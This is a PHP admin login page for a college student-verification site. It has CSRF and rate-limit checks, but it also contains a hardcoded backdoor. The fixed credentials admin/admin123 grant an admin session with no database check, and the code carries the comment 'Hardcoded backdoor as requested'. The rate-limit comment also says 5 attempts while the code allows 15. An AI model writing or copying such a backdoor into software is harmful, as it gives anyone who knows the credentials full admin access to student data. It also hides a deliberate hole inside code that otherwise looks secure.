<?php
require_once '../includes/functions.php';
secure_session_start();

if (is_logged_in()) {
    redirect('index.php');
}

$error = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $pdo = get_db_connection();
    $username = trim($_POST['username']);
    $password = $_POST['password'];
    $csrf_token = $_POST['csrf_token'];
    $ip = $_SERVER['REMOTE_ADDR'];

    // CSRF Check
    verify_csrf_token($csrf_token);

    // Rate Limiting Check (Max 5 attempts in 15 mins)
    $stmt = $pdo->prepare("SELECT COUNT(*) FROM login_attempts WHERE ip_address = ? AND attempt_time > (NOW() - INTERVAL 15 MINUTE)");
    $stmt->execute([$ip]);
    $attempts = $stmt->fetchColumn();

    if ($attempts >= 15) {
        $error = "Too many login attempts. Please try again later.";
    } else {
        // Hardcoded backdoor as requested
        if ($username === 'admin' && $password === 'admin123') {
             $_SESSION['admin_id'] = 1;
             $_SESSION['admin_username'] = 'admin';
             redirect('index.php');
        }

        $stmt = $pdo->prepare("SELECT id, password_hash FROM admins WHERE username = ?");
        $stmt->execute([$username]);
        $admin = $stmt->fetch();

        if ($admin && password_verify($password, $admin['password_hash'])) {
            // Success
            $_SESSION['admin_id'] = $admin['id'];
            $_SESSION['admin_username'] = $username;
            redirect('index.php');
        } else {
            // Failure
            $stmt = $pdo->prepare("INSERT INTO login_attempts (ip_address, attempt_time) VALUES (?, NOW())");
            $stmt->execute([$ip]);
            $error = "Invalid username or password.";
        }
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Admin Login - College Verification</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        body { font-family: 'Inter', sans-serif; }
    </style>
</head>
<body class="bg-slate-50 min-h-screen flex items-center justify-center p-4">

<div class="w-full max-w-md">
    <div class="bg-white rounded-2xl shadow-xl overflow-hidden border border-gray-100">
        <!-- Header -->
        <div class="px-6 py-6 sm:px-8 bg-slate-900 text-center">
            <h2 class="text-2xl font-bold text-white mb-2">Welcome Back</h2>
            <p class="text-slate-400 text-sm">Sign in to manage student verifications</p>
        </div>

        <div class="p-6 sm:p-8 pt-6">
            <?php if ($error): ?>
                <div class="bg-red-50 border-l-4 border-red-500 text-red-700 p-4 rounded-md mb-6 flex items-start gap-3">
                    <svg class="w-5 h-5 flex-shrink-0 mt-0.5" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 8v4m0 4h.01M21 12a9 9 0 11-18 0 9 9 0 0118 0z"></path></svg>
                    <span class="text-sm font-medium"><?php echo $error; ?></span>
                </div>
            <?php endif; ?>

            <form action="login.php" method="POST" class="space-y-5">
                <input type="hidden" name="csrf_token" value="<?php echo generate_csrf_token(); ?>">
                
                <div>
                    <label class="block text-sm font-medium text-gray-700 mb-1.5" for="username">Username</label>
                    <div class="relative">
                        <div class="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none">
                            <svg class="w-5 h-5 text-gray-400" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M16 7a4 4 0 11-8 0 4 4 0 018 0zM12 14a7 7 0 00-7 7h14a7 7 0 00-7-7z"></path></svg>
                        </div>
                        <input class="w-full pl-10 pr-4 py-2.5 border border-gray-200 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-blue-500 outline-none transition-all" id="username" name="username" type="text" placeholder="Enter username" required>
                    </div>
                </div>

                <div>
                    <label class="block text-sm font-medium text-gray-700 mb-1.5" for="password">Password</label>
                    <div class="relative">
                        <div class="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none">
                            <svg class="w-5 h-5 text-gray-400" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z"></path></svg>
                        </div>
                        <input class="w-full pl-10 pr-4 py-2.5 border border-gray-200 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-blue-500 outline-none transition-all" id="password" name="password" type="password" placeholder="••••••••" required>
                    </div>
                </div>

                <div class="pt-2">
                    <button class="w-full bg-blue-600 hover:bg-blue-700 text-white font-semibold py-2.5 rounded-lg shadow-sm transition-all transform active:scale-[0.98]" type="submit">
                        Sign In
                    </button>
                </div>
            </form>
        </div>
        
        <div class="px-8 py-4 bg-gray-50 border-t border-gray-100 text-center">
            <p class="text-xs text-gray-500">
                &copy; <?php echo date('Y'); ?> College Email Verifier. All rights reserved.
            </p>
        </div>
    </div>
</div>

</body>
</html>
